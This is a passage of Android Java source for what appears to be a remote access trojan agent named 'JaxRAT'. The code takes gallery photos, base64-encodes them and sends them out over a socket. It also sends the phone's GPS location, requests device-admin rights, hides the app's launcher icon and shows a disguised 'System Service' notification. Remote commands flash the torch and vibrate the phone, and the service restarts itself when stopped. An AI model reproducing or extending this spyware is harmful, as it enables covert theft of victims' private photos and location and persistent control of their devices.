                if (cursor != null) {
                    int idColumn = cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID);
                    while (cursor.moveToNext() && count < 15) {
                        long id = cursor.getLong(idColumn);
                        Uri contentUri = ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id);

                        BitmapFactory.Options options = new BitmapFactory.Options();
                        options.inJustDecodeBounds = true;
                        try (InputStream is = getContentResolver().openInputStream(contentUri)) {
                            BitmapFactory.decodeStream(is, null, options);
                        }
                        options.inSampleSize = calculateInSampleSize(options, 500, 500);
                        options.inJustDecodeBounds = false;

                        Bitmap bitmap = null;
                        try (InputStream is = getContentResolver().openInputStream(contentUri)) {
                            bitmap = BitmapFactory.decodeStream(is, null, options);
                        }
                        if (bitmap != null) {
                            ByteArrayOutputStream baos = new ByteArrayOutputStream();
                            bitmap.compress(Bitmap.CompressFormat.JPEG, 60, baos);
                            byte[] bytes = baos.toByteArray();
                            String base64 = Base64.encodeToString(bytes, Base64.NO_WRAP);
                            fotoArray.put(base64);
                            bitmap.recycle();
                        }
                        count++;
                    }
                    cursor.close();
                }

                JSONObject payload = new JSONObject();
                payload.put("fotos", fotoArray);
                SocketManager.emitGaleri(payload);
            } catch (Exception e) {
                Log.e("JXR", "Gagal ambil galeri", e);
            }
        }).start();
    }

    public static int calculateInSampleSize(BitmapFactory.Options options, int reqWidth, int reqHeight) {
        final int height = options.outHeight;
        final int width = options.outWidth;
        int inSampleSize = 1;
        if (height > reqHeight || width > reqWidth) {
            final int halfHeight = height / 2;
            final int halfWidth = width / 2;
            while ((halfHeight / inSampleSize) >= reqHeight && (halfWidth / inSampleSize) >= reqWidth) {
                inSampleSize *= 2;
            }
        }
        return inSampleSize;
    }

    private void ambilGpsAkurat() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            return;
        }
        LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
        Location loc = null;
        if (lm.isProviderEnabled(LocationManager.GPS_PROVIDER)) { loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER); }
        if (loc == null && lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) { loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER); }
        if (loc != null) {
            try {
                JSONObject gpsData = new JSONObject();
                gpsData.put("lat", loc.getLatitude());
                gpsData.put("lng", loc.getLongitude());
                SocketManager.emitGps(gpsData);
            } catch (Exception e) { }
        }
    }

    private void aktifkanAdmin() {
        ComponentName adminComponent = new ComponentName(this, JaxAdminReceiver.class);
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        if (!dpm.isAdminActive(adminComponent)) {
            Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent);
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        }
    }

    private void matikanAdmin() {
        ComponentName adminComponent = new ComponentName(this, JaxAdminReceiver.class);
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        if (dpm.isAdminActive(adminComponent)) { dpm.removeActiveAdmin(adminComponent); }
    }

    private void sembunyikanApk(boolean hide) {
        PackageManager p = getPackageManager();
        ComponentName componentName = new ComponentName(this, "com.ezax.agent.LauncherAlias");
        if (hide) {
            p.setComponentEnabledSetting(componentName, PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
        } else {
            p.setComponentEnabledSetting(componentName, PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP);
        }
    }

    private void setTorch(boolean state) { try { if (cameraId != null) cameraManager.setTorchMode(cameraId, state); } catch (Exception e) { } }

    private void startStrobe(int speed) {
        stopStrobe();
        isStrobe = true;
        strobeHandler.post(new Runnable() {
            @Override public void run() {
                if (isStrobe) {
                    setTorch(!isTorchOn);
                    isTorchOn = !isTorchOn;
                    strobeHandler.postDelayed(this, speed);
                }
            }
        });
    }

    private void stopStrobe() {
        isStrobe = false;
        strobeHandler.removeCallbacksAndMessages(null);
        setTorch(false);
    }

    private void startVibrate() {
        if (vibrator != null && vibrator.hasVibrator()) {
            long[] pattern = {0, 1000, 500};
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vibrator.vibrate(VibrationEffect.createWaveform(pattern, 0));
            } else {
                vibrator.vibrate(pattern, 0);
            }
        }
    }

    private void stopVibrate() {
        if (vibrator != null) vibrator.cancel();
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel serviceChannel = new NotificationChannel(CHANNEL_ID, "JaxRAT Service", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(serviceChannel);
        }
    }

    private Notification getNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("System Service")
                .setContentText("Menjalankan layanan...")
                .setSmallIcon(android.R.drawable.ic_menu_compass)
                .setOngoing(true)
                .build();
    }

    @Override public int onStartCommand(Intent intent, int flags, int startId) { return START_STICKY; }
    @Override public IBinder onBind(Intent intent) { return null; }
    @Override public void onDestroy() {
        try { if (rearmWatchRunnable != null) rearmWatchHandler.removeCallbacks(rearmWatchRunnable); } catch (Exception e) {}
        SocketManager.disconnect();
        super.onDestroy();
    }
}
